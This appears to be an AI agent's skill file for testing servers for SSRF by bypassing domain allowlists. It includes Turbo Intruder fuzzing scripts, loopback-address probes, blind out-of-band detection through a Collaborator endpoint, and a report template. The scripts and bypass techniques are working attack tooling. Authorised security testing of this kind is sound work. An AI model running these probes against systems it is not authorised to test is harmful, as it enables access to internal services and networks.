---
name: url-validation-bypass
description: Use when testing for Server-Side Request Forgery (SSRF), CORS misconfiguration, open redirect, or HTTP Host header bypass where the server validates input against an allowlist of permitted domains or URLs.
---

Follow this methodology step by step to determine if the server is vulnerable to SSRF via whitelist-based input filter bypass.

# Step 1 — Confirm the injection point and baseline

1. Send the original request and record the response (status code, body, size) as the **baseline**.
2. Resend the request with the URL parameter changed to `http://127.0.0.1/`.
   - If the server returns internal content → **SSRF confirmed directly, skip to Step 5.**
   - If the response is blocked or rejected → the server likely validates against an allowlist. Proceed to Step 2.

# Step 2 — Allowlist bypass via URL parsing inconsistencies

The server may extract and validate only the hostname portion of the URL. Exploit parser inconsistencies to smuggle a bypass target while satisfying the allowlist check.

Use `mcp__turbo__start_run` with the script below.

**Before running, configure these two variables:**
- `domain` — the allowed domain identified in Step 1 (the value the server accepts)
- `bypass` — the target you want the server to connect to:
  - Use `127.0.0.1` or `localhost` for in-band confirmation

**Encoding — set the `safe` argument in `urllib.quote` based on the injection context.** For cookies, query parameters, and form-encoded body parameters, use `safe=''` to fully URL-encode the payload. Disable encoding for HTTP headers.

```python
# -*- coding: utf-8 -*-
import io
import json
import urllib

def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=5,
                           requestsPerConnection=100,
                           pipeline=False,
                           engine=Engine.BURP
                           )

    domain = "example.com"   # ← replace with the allowed domain from Step 1
    bypass = 'localhost'     # ← replace with bypass target (loopback or 127.0.0.1)

    with io.open('./assets/domain_allow_list_bypass.json', 'r', encoding='utf-8') as f:
        data = json.loads(f.read())

    payloads = []
    for entry in data['payloads']:
        payloads.append(entry['payload'].replace('<allowed>', domain).replace('<attacker>', bypass))

    for payload in payloads:
        engine.queue(target.req, urllib.quote(payload.encode('utf-8'), safe=''))


def handleResponse(req, interesting):
    table.add(req)
```

**What to look for:** Any response that differs from the blocked baseline — different status code, body content, size — indicates a successful bypass.

- Bypass found → **skip to Step 5.**
- Nothing found → proceed to Step 3.

# Step 3 — Allowlist bypass via loopback address variations

The server may use a blocklist to block known loopback representations. Test alternative encodings and formats of loopback IPs that may evade it.

**Encoding — set the `safe` argument in `urllib.quote` based on the injection context.** For cookies, query parameters, and form-encoded body parameters, use `safe=''` to fully URL-encode the payload. Disable encoding for HTTP headers.

Use `mcp__turbo__start_run` with the script below.

```python
# -*- coding: utf-8 -*-
import io
import json
import urllib

def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=5,
                           requestsPerConnection=100,
                           pipeline=False,
                           engine=Engine.BURP
                           )

    with io.open('./assets/loopback.json', 'r', encoding='utf-8') as f:
        data = json.loads(f.read())

    payloads = []
    for entry in data['payloads']:
        payloads.append(entry['payload'])

    for payload in payloads:
        engine.queue(target.req, urllib.quote(payload.encode('utf-8'), safe=''))


def handleResponse(req, interesting):
    table.add(req)
```

**What to look for:** Any response that differs from the blocked baseline — different status code, body content, size — indicates a successful bypass.

- Bypass found → **skip to Step 5.**
- Nothing found → try URL-encoding and double-encoding: some servers recursively decode input.
- Still nothing found → proceed to Step 4.

# Step 4 — Blind SSRF via out-of-band interaction

If all in-band tests return no visible difference, the server may still be making outbound connections. Test using an out-of-band Collaborator endpoint:

1. Call `generate_collaborator_payload` to obtain a Collaborator domain.
2. Repeat Steps 2 and 3, replacing `bypass` variable with the Collaborator domain.
3. After the run completes, check Collaborator for DNS lookups or HTTP requests.

- Collaborator receives a hit → **SSRF confirmed, proceed to Step 5.**

# Step 5 — Report results

**If an in-band bypass was found** (response differed from baseline):

The target is vulnerable to SSRF. Use this reproduction template — fill in the specifics from your test:

```
The <parameter> is vulnerable to SSRF via allowlist bypass.

Steps to reproduce:
1. Send the original request with <parameter>=<original_value> and observe the baseline response (<status>, <size>).
2. Change <parameter> to <bypass_payload> — the server accepts the value, bypasses the allowlist, and connects to the internal target.
3. Observe the response differs from baseline: <what changed — status code / body content / size/ collaborator interaction>.

Bypass technique: <URL parsing inconsistency / loopback variation / other>

```

**If no bypass was found:**

Testing did not produce a bypass. The server's input validation successfully blocked all tested payloads. Report as a false positive.
